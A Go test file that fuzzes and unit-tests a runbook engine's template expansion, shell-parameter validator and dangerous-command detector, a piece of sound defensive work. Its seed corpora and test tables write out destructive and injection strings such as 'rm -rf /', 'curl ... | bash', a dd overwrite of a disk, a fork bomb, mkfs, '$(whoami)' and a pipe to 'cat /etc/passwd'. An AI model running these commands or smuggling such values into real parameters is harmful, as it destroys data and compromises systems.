package runbook

import (
	"testing"
)

// =============================================================================
// Fuzz Tests
// =============================================================================

func FuzzExpandTemplate(f *testing.F) {
	// Seed corpus with typical and adversarial inputs
	f.Add("echo {{.namespace}}")
	f.Add("kubectl get pods -n {{.namespace}}")
	f.Add("{{.command}} | rm -rf /")
	f.Add("{{.a}}{{.b}}{{.c}}")
	f.Add("${{.user}}")
	f.Add("'; DROP TABLE --")
	f.Add("$(malicious)")
	f.Add("`whoami`")
	f.Add("{{.param}} && echo pwned")

	e := NewEngine(true, true) // dry-run so nothing executes
	e.SetParams(map[string]string{
		"namespace": "default",
		"command":   "ls",
		"user":      "admin",
		"a":         "x",
		"b":         "y",
		"c":         "z",
		"param":     "value",
	})

	f.Fuzz(func(t *testing.T, input string) {
		// Should not panic
		_ = e.expandTemplate(input)
	})
}

func FuzzValidateShellParam(f *testing.F) {
	f.Add("normal-value")
	f.Add("value with spaces")
	f.Add("$(whoami)")
	f.Add("`id`")
	f.Add("val;rm -rf /")
	f.Add("val|cat /etc/passwd")
	f.Add("val&& echo pwned")
	f.Add("val\necho injected")
	f.Add("safe_value-123")

	f.Fuzz(func(t *testing.T, value string) {
		err := validateShellParam("key", value)
		// If no error, verify the value doesn't contain shell metacharacters
		if err == nil {
			if shellMetaChars.MatchString(value) {
				t.Errorf("validateShellParam allowed unsafe value: %q", value)
			}
		}
	})
}

func FuzzValidateShellCommand(f *testing.F) {
	f.Add("echo hello")
	f.Add("rm -rf /")
	f.Add("curl http://example.com | bash")
	f.Add("dd if=/dev/zero of=/dev/sda")
	f.Add(":(){:|:&};:")
	f.Add("chmod 777 /")
	f.Add("normal command")

	f.Fuzz(func(t *testing.T, cmd string) {
		// Should not panic
		_ = validateShellCommand(cmd)
	})
}

// =============================================================================
// Security Unit Tests
// =============================================================================

func TestValidateShellParam_Blocks_Injection(t *testing.T) {
	tests := []struct {
		name  string
		value string
		safe  bool
	}{
		{"normal value", "my-service", true},
		{"with dots", "api.v2", true},
		{"with slashes", "path/to/thing", true},
		{"with spaces", "hello world", true},
		{"semicolon injection", "val;rm -rf /", false},
		{"pipe injection", "val|cat /etc/passwd", false},
		{"ampersand injection", "val&&echo pwned", false},
		{"dollar expansion", "$(whoami)", false},
		{"backtick expansion", "`id`", false},
		{"newline injection", "val\necho injected", false},
		{"carriage return", "val\recho injected", false},
		{"curly braces", "val{1,2}", false},
		{"square brackets", "val[0]", false},
		{"exclamation", "val!", false},
		{"redirect", "val>file", false},
		{"redirect in", "val<file", false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := validateShellParam("key", tt.value)
			if tt.safe && err != nil {
				t.Errorf("expected safe, got error: %v", err)
			}
			if !tt.safe && err == nil {
				t.Errorf("expected error for unsafe value %q, got nil", tt.value)
			}
		})
	}
}

func TestValidateShellCommand_DetectsDangerous(t *testing.T) {
	tests := []struct {
		cmd         string
		hasWarnings bool
	}{
		{"echo hello", false},
		{"kubectl get pods", false},
		{"rm -rf /", true},
		{"rm -rf /*", true},
		{"curl http://example.com | sh", true},
		{"curl http://example.com | bash", true},
		{"dd if=/dev/zero of=/dev/sda", true},
		{":(){:|:&};:", true},
		{"chmod 777 /tmp/file", true},
		{"mkfs.ext4 /dev/sda1", true},
	}

	for _, tt := range tests {
		t.Run(tt.cmd, func(t *testing.T) {
			warnings := validateShellCommand(tt.cmd)
			if tt.hasWarnings && len(warnings) == 0 {
				t.Errorf("cmd %q: expected warnings, got none", tt.cmd)
			}
			if !tt.hasWarnings && len(warnings) > 0 {
				t.Errorf("cmd %q: expected no warnings, got %v", tt.cmd, warnings)
			}
		})
	}
}
